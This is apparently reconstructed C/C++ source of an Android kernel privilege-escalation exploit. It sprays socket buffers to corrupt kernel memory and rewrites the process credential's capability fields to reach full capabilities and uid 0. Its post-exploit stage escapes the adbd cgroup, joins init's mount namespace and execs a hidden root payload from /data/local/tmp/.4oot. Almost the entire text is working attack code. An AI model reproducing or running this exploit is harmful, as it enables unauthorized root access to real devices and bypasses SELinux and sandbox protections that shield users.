        for (int wave = 0; wave < 24; ++wave) {
            unsigned made = 0;
            for (unsigned i = 0; i < 256; ++i) {
                int sfd = g_carrier_fds[i + 256][1];
                if (g_carrier_fds[i + 256][0] >= 0 && sfd >= 0 &&
                    send(sfd, spray_buf, 16000, 64 ) == 16000) {
                    ++made;
                    ++g_carrier_sends[i + 256];
                }
                usleep(60);
            }
            if (!attempt) log_printf("[*] wave %u made=%d rings=%u\n", wave, made, 0);
            sprayed += made;
        }
    }
    log_printf("[*] rings=0\n");

    for (unsigned i = 0; i < n_pressure; ++i) if (pressure[i] >= 0) { close(pressure[i]); pressure[i] = -1; }
    for (int i = 0; i < 64; ++i) if (leak_socks[i] >= 0) { close(leak_socks[i]); leak_socks[i] = -1; }
    g_carrier_sends_total = sprayed;
    log_printf("[*] probe %u in block, sprayed %d datagrams\n", 0, sprayed);

    if (armed && !claimed) {
        log_printf("[*] child kept open; target block unverified\n");
        goto cleanup_keep_child;
    }

    log_printf("[*] closing child (destructor trigger)\n");
    close(child); child = -1;
    usleep(1000);
    log_printf("[*] child closed; scanning carriers\n");
    if (attempt <= 99) {
        int hits = scan_carriers_for_overwrite(pattern);
        log_printf("[%c] msg readback hits=%u ring hits=%u\n", hits ? '+' : '-', (unsigned)hits, 0);
    }
    rc = 0;

cleanup_keep_child:

    if (cap_fd >= 0) {
        ioctl(cap_fd, PERF_EVENT_IOC_DISABLE, 0);
        if (cap_ring.base) munmap(cap_ring.base, cap_ring.len);
        close(cap_fd); cap_fd = -1; cap_ring.base = nullptr;
    }
    close_all_carriers();
    for (unsigned i = 0; i < n_small; ++i) { close(small_pipes[i][0]); close(small_pipes[i][1]); }
    for (unsigned i = 0; i < n_big; ++i) { close(big_pipes[i][0]); close(big_pipes[i][1]); }
    for (int i = 0; i < 3000; ++i) if (sockfds[i] >= 0) { close(sockfds[i]); sockfds[i] = -1; }
    for (unsigned i = 0; i < n_pressure; ++i) if (pressure[i] >= 0) close(pressure[i]);
    for (int i = 0; i < 64; ++i) if (leak_socks[i] >= 0) close(leak_socks[i]);

    if (!claimed && armed && child >= 0) {
        log_printf("[*] parking stale child in keeper process\n");
        pid_t k = fork();
        if (k == 0) {
            setsid();
            signal(1, SIG_IGN); signal(2, SIG_IGN); signal(3, SIG_IGN); signal(15, SIG_IGN);
            int devnull = open("/dev/null", O_RDWR);
            if (devnull >= 0) {
                dup2(devnull, 0); dup2(devnull, 1); dup2(devnull, 2);
                if (devnull >= 3) close(devnull);
            }
            for (;;) pause();
        }
        if (k < 0) { log_printf("[!] stale-child keeper fork failed; halting safely\n"); for (;;) pause(); }
        close(child); child = -1;
    }
    if (client >= 0) close(client);
    if (child >= 0) close(child);
    free(spray_buf);
    return rc;
cleanup:
    rc = -1;
    goto cleanup_keep_child;
#endif
}

static int escalate_caps(uint64_t cred_addr, unsigned cpu, int attempt_base) {
    HelperStatus st;
    if (!request_helper_status(&st)) {
        log_printf("[-] caps: helper status failed\n");
        return -1;
    }
    int writes = 0;
    for (unsigned field = 0; field < 5; ++field) {
        for (int retry = 1; retry <= 8; ++retry) {
            uint64_t cur = st.cap[field];
            if (cur == FULL_CAPS) break;
            if (retry == 8) {
                log_printf("[-] caps: %s stuck (cur=%#x/%#x want=%#x/%#x)\n",
                           kCapFields[field].name,
                           (uint32_t)cur, (uint32_t)(cur >> 32),
                           (uint32_t)(FULL_CAPS & 0xffffffffu), (uint32_t)(FULL_CAPS >> 32));
                return -1;
            }

            uint32_t delta_lo = (uint32_t)cur + 1;
            uint32_t delta_hi = (uint32_t)(cur >> 32) - 511;
            uint64_t addr = cred_addr + kCapFields[field].cred_off;
            log_printf("[*] caps: %s target=%#llx/%#llx cur=%#x/%#x want=%#x/%#x delta=%#x/%#x\n",
                       kCapFields[field].name, (unsigned long long)addr,
                       (unsigned long long)(addr + 4),
                       (uint32_t)cur, (uint32_t)(cur >> 32),
                       (uint32_t)(FULL_CAPS & 0xffffffffu), (uint32_t)(FULL_CAPS >> 32),
                       delta_lo, delta_hi);
            int rc = run_kernel_exploit_attempt(addr, (int)delta_lo,
                                                addr + 4, (int)delta_hi,
                                                cpu, attempt_base + 100 + (int)field);
            if (rc != 0) {
                log_printf("[!] caps: run_attempt rc=%d for %s\n", rc, kCapFields[field].name);
            } else {
                if (!request_helper_status(&st)) {
                    log_printf("[-] caps: helper status failed after %s\n", kCapFields[field].name);
                    return -1;
                }

                for (int p = 49; p && st.cap[field] != FULL_CAPS; --p) {
                    usleep(5000);
                    if (!request_helper_status(&st)) {
                        log_printf("[-] caps: helper status failed after %s\n", kCapFields[field].name);
                        return -1;
                    }
                }
                if (st.cap[field] != FULL_CAPS)
                    log_printf("[!] caps: %s not applied within 250 ms; retrying\n", kCapFields[field].name);
                ++writes;
            }
        }
        log_printf("[+] caps: %s = %#x/%#x\n", kCapFields[field].name,
                   (uint32_t)(FULL_CAPS & 0xffffffffu), (uint32_t)(FULL_CAPS >> 32));
    }
    bool caps_ok = st.has_caps_report;
    for (unsigned f = 0; f < 5 && caps_ok; ++f)
        if (st.cap[f] != FULL_CAPS) caps_ok = false;
    bool uid_ok = st.self_proc_ok && st.self_proc_uid == 0;
    if (!caps_ok || !uid_ok || st.self_enforce != 0) {
        log_printf("[-] caps: final status invalid (caps_ok=%d %#llx/%#llx/%#llx/%#llx/%#llx "
                   "uid_ok=%d uid=%u enforce=%d)\n", caps_ok,
                   (unsigned long long)st.cap[0], (unsigned long long)st.cap[1],
                   (unsigned long long)st.cap[2], (unsigned long long)st.cap[3],
                   (unsigned long long)st.cap[4], uid_ok, st.self_proc_uid, st.self_enforce);
        return -1;
    }
    log_printf("[+] caps full: CapInh=%#llx CapPrm=%#llx CapEff=%#llx CapBnd=%#llx CapAmb=%#llx writes=%d\n",
               (unsigned long long)st.cap[0], (unsigned long long)st.cap[1],
               (unsigned long long)st.cap[2], (unsigned long long)st.cap[3],
               (unsigned long long)st.cap[4], writes);
    return 0;
}

static void helper_process_main() {

    cpu_set_t mask; CPU_ZERO(&mask); CPU_SET(2, &mask);
    if (sched_setaffinity(0, sizeof(mask), &mask) != 0)
        log_printf("[!] sched_setaffinity(%d): %s\n", 2, strerror(errno));
    prctl(PR_SET_PDEATHSIG, SIGKILL);

    uint32_t ready = HELPER_READY_MAGIC;
    log_printf("[helper] started\n");
    if (sys_write(4, &ready, 4) != 4) _exit(130);

    char cmd = 0;
    if (sys_read(3, &cmd, 1) != 1) _exit(131);

    uint64_t own_slide = 0;
    if (sub_21F6CC(&own_slide) != 0) own_slide = 0;
    if (sys_write(4, &ready, 4) != 4) _exit(132);
    if (sys_write(4, &own_slide, 8) != 8) _exit(132);

    while (sys_read(3, &cmd, 1) == 1) {
        if (cmd == 'R') { stage2_post_exploit(); _exit(135); }

        HelperStatus st = {};
        st.magic = HELPER_STATUS_MAGIC;

        if (cmd == 'Z') {

            uint64_t base_pairs[64] = {}, new_pairs[64] = {};
            uint32_t nbase = 0, nnew = 0;
            int base_rc = soft_perf_regs_leak(0xFFFFFFFFu, 1, base_pairs, &nbase);
            errno = 0;
            st.setuid0_rc = (int32_t)syscall(NR_setuid, 0);
            st.setuid0_errno = errno;
            int new_rc = soft_perf_regs_leak(0xFFFFFFFFu, 1, new_pairs, &nnew);
            uint64_t reg = 0;
            if (base_rc == 0 && new_rc == 0 && nnew) {
                for (uint32_t i = 0; i < nnew; ++i) {
                    uint64_t v = new_pairs[2*i];
                    if (v + 0x4000000000ULL < 0xFFFFFFC000000000ULL) continue;
                    bool in_base = false;
                    for (uint32_t j = 0; j < nbase; ++j)
                        if (base_pairs[2*j] == v) { in_base = true; break; }
                    if (!in_base) { reg = v; break; }
                }
            }
            st.reg_cred = reg;
        }
        st.resuid[0] = st.resuid[1] = st.resuid[2] = 0;
        syscall(SYS_getresuid, &st.resuid[0], &st.resuid[1], &st.resuid[2]);
        st.self_proc_ok = read_proc_uid_status(syscall(SYS_gettid), &st.self_proc_uid) ? 1 : 0;
        st.self_enforce = (uint32_t)read_selinux_enforce();

        st.has_caps_report = read_proc_capabilities("/proc/self/status", st.cap);

        sys_write(4, &st, sizeof(st));
        log_printf("[helper] %c uid=%d euid=%d setuid(0)=%d/%d resuid=%d/%d/%d "
                   "caps=%#llx/%#llx/%#llx/%#llx/%#llx\n",
                   cmd, (int)syscall(NR_getuid), (int)syscall(NR_geteuid),
                   st.setuid0_rc, st.setuid0_errno,
                   st.resuid[0], st.resuid[1], st.resuid[2],
                   (unsigned long long)st.cap[0], (unsigned long long)st.cap[1],
                   (unsigned long long)st.cap[2], (unsigned long long)st.cap[3],
                   (unsigned long long)st.cap[4]);
        if (cmd == 'R') break;
    }
    _exit(133);
}

static void stage2_post_exploit() {

    char self_cgroup[256] = {0};
    size_t cg_len = 0;
    char *cg_buf = read_file_to_buf("/proc/self/cgroup", &cg_len, 255);
    if (cg_buf) { snprintf(self_cgroup, sizeof(self_cgroup), "%s", cg_buf); free(cg_buf); }
    char self_mnt_ns[128] = "(simulated)", init_mnt_ns[128] = "(simulated)";
#ifndef _WIN32
    readlink("/proc/self/ns/mnt", self_mnt_ns, sizeof(self_mnt_ns) - 1);
    readlink("/proc/1/ns/mnt", init_mnt_ns, sizeof(init_mnt_ns) - 1);
#endif
    int moves = 0;
    if (kSimulation) {
        for (int i = 0; i < 18; ++i)
            log_printf("[trace] cgroup escape write tid -> %s\n", kCgroupPaths[i]);
        log_printf("[*] escaped adbd cgroup (self=%s, 18 moves simulated)\n", self_cgroup);
        log_printf("[trace] open(\"/proc/1/ns/mnt\", O_CLOEXEC) then setns(fd, CLONE_NEWNS=0x20000) "
                   "(%s -> %s)\n", self_mnt_ns, init_mnt_ns);
    } else {
        for (int i = 0; i < 18; ++i)
            if (write_cgroup_pid(kCgroupPaths[i], syscall(SYS_gettid)) == 0) {
                ++moves;
                log_printf("[*] cgroup move -> %s\n", kCgroupPaths[i]);
            }
        if (!moves) {

            mount(nullptr, "/sys/fs/cgroup", nullptr, MS_REMOUNT, nullptr);
            for (int i = 0; i < 18; ++i)
                if (write_cgroup_pid(kCgroupPaths[i], syscall(SYS_gettid)) == 0) {
                    ++moves;
                    log_printf("[*] cgroup move (after remount) -> %s\n", kCgroupPaths[i]);
                }
        }
        log_printf(moves ? "[*] escaped adbd cgroup (self=%s, %d moves)\n"
                         : "[!] cgroup escape failed (self=%s)\n", self_cgroup, moves);

        int fd = syscall(SYS_openat, AT_FDCWD, "/proc/1/ns/mnt", 0x80000, 0);
        if (fd >= 0) {
            if (syscall(SYS_setns, fd, CLONE_NEWNS) == 0)
                log_printf("[*] joined init mount ns (%s -> %s)\n", self_mnt_ns, init_mnt_ns);
            else
                log_printf("[!] setns init mnt failed: %s (self=%s init=%s)\n",
                           strerror(errno), self_mnt_ns, init_mnt_ns);
            close(fd);
        } else {
            log_printf("[!] init mnt ns open failed: %s\n", strerror(errno));
        }
    }

    setenv("PATH", "/product/bin:/apex/com.android.runtime/bin:/apex/com.android.art/bin:"
                   "/system_ext/bin:/system/bin:/system/xbin:/odm/bin:/vendor/bin:/vendor/xbin", 1);
    setenv("4oot_STAGE_DIR", "/data/local/tmp/.4oot", 1);
    setenv("4oot_KMI", "android12-5.10", 1);
    setenv("4OOT_LIVE_ROOT_STAGE", "1", 1);

    if (kSimulation) {
        log_printf("[trace] stage2 child: execv(\"/data/local/tmp/.4oot/4oot-root\") "
                   "after closing fds 3,4\n");
        log_printf("[+] 4oot stage complete; parking\n");
        log_printf("[trace] restore selinux enforcing: write(\"1\") -> /sys/fs/selinux/enforce\n");
        return;
    }

    pid_t pid = fork();
    if (pid) {
        uint32_t statusbuf[32];
        for (;;) {
            memset(statusbuf, 0, sizeof(statusbuf));
            if (waitid(P_PID, (id_t)pid, (siginfo_t*)statusbuf, WEXITED|WNOHANG|WNOWAIT) == 0 &&
                statusbuf[1] == (uint32_t)pid) break;
            if (access("/system/bin/su", F_OK) == 0) break;
            usleep(500000);
        }
        log_printf("[+] 4oot stage complete; parking\n");
        int efd = syscall(SYS_openat, AT_FDCWD, "/sys/fs/selinux/enforce", 524289, 0);
        if (efd >= 0) {
            if (sys_write(efd, "1", 1) == 1) log_printf("[+] selinux enforcing restored\n");
            else log_printf("[!] selinux enforce write: %s\n", strerror(errno));
            close(efd);
        } else {
            log_printf("[!] selinux enforce open: %s\n", strerror(errno));
        }
        if (kSimulation) return;
        for (;;) pause_forever();
    }

    close(3); close(4);
    char *argv[] = {(char*)"/data/local/tmp/.4oot/4oot-root", nullptr};
    execv(argv[0], argv);
    log_printf("[-] stage exec %s: %s\n", argv[0], strerror(errno));
    _exit(126);
}

int main(int argc, char **argv) { return main_reconstructed(argc, argv); }
